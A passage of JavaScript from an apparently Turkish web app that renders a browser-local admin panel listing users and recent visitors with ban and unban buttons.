    div.innerHTML = `<div><strong>${esc(h.type || 'işlem')}</strong> — <span style="color:#888;">${new Date(h.ts).toLocaleString()}</span><br><span style="font-size:12px;">${esc(h.detail || '')}</span></div>`;
    wrap.appendChild(div);
  });
}

function openAdmin(){
  if (!state.user || state.user.role !== 'Yetkili Kurucu'){
    toast('Bu panel sadece kurucu için.');
    return;
  }
  state.currentService = 'admin';
  const panel = $('servicePanel');
  const users = DB.getUsers();
  const lastUsers = LastUsersDB.get();
  panel.innerHTML = `
    <div class="service-title">🛡 Kurucu Panel</div>
    <div class="service-desc">Kullanıcı listesi, ban, son kullanan. Sadece bu tarayıcıdaki kayıtlar.</div>
    <div style="font-weight:700;margin-bottom:8px;">👥 Kullanıcılar (${Object.keys(users).length})</div>
    <div id="adminUserList"></div>
    <div style="font-weight:700;margin-top:16px;margin-bottom:8px;">🕐 Son Kullananlar (${lastUsers.length})</div>
    <div id="adminLastList"></div>
    <div class="service-output" id="svcOutput">> Yönetici: ${esc(state.user.username)}</div>
  `;
  const ul = $('adminUserList');
  if (!Object.keys(users).length) ul.innerHTML = '<div style="color:#888;">Kayıtlı kullanıcı yok.</div>';
  else Object.entries(users).forEach(([email, u]) => {
    const div = document.createElement('div');
    div.className = 'friend-row';
    div.innerHTML = `<div><strong>${esc(u.username)}</strong> <span style="color:#888;">(${esc(email)})</span><br><span style="font-size:11px;">Rol: ${esc(u.role || 'Üye')} ${u.banned ? '• BANLI' : ''}</span></div>
      <div><button class="game-tab" data-ban="${esc(email)}">${u.banned ? 'BAN KALDIR' : 'BANLA'}</button></div>`;
    div.querySelector('[data-ban]').onclick = () => {
      users[email].banned = !users[email].banned;
      DB.saveUsers(users);
      toast(users[email].banned ? 'Banlandı' : 'Ban kaldırıldı');
      openAdmin();
    };
    ul.appendChild(div);
  });
  const ll = $('adminLastList');
  if (!lastUsers.length) ll.innerHTML = '<div style="color:#888;">Kayıt yok.</div>';
  else lastUsers.slice(0, 20).forEach(l => {
    const div = document.createElement('div');
    div.className = 'friend-row';
    div.innerHTML = `<div>${esc(l.username)} — <span style="color:#888;">${new Date(l.ts).toLocaleString()}</span></div>`;
    ll.appendChild(div);
  });
}
